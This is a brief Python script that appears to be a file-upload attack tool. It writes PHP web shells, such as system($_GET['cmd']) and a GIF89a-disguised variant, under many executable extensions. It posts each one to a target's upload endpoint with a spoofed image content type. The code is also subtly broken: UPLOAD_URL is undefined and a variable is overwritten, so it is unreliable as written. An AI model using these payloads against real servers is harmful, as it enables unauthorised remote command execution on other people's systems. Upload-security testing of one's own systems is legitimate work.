#!/usr/bin/env python3
import requests
import sys

# Test file generation
payloads = [
    "<?php echo 'VULN'; ?>",
    "<?php system($_GET['cmd']); ?>",
    "<?php exec($_GET['cmd']); ?>",
    "GIF89a; <?php system($_GET['cmd']); ?>",
    "<?php echo 'VULN'; ?>",
]

extensions = [
    ".php", ".php3", ".php4", ".php5", ".phtml",
    ".phar", ".inc", ".cgi", ".pl", ".py",
]

files = [
    "test.jpg", "test.png", "test.gif", "test.pdf",
    "test.doc", "test.xls", "test.txt", "test.xml",
]

for ext in extensions:
    for payload in payloads:
        # Create test file
        with open(f"test{ext}", "w") as f:
            f.write(payload)
        
        # Upload test
        files = {'upload': (f"test{ext}", open(f"test{ext}", 'rb'), 'image/jpeg')}
        try:
            response = requests.post(UPLOAD_URL, files=files)
            print(f"Uploaded: test{ext} - Status: {response.status_code}")
        except Exception as e:
            print(f"Error uploading test{ext}: {e}")
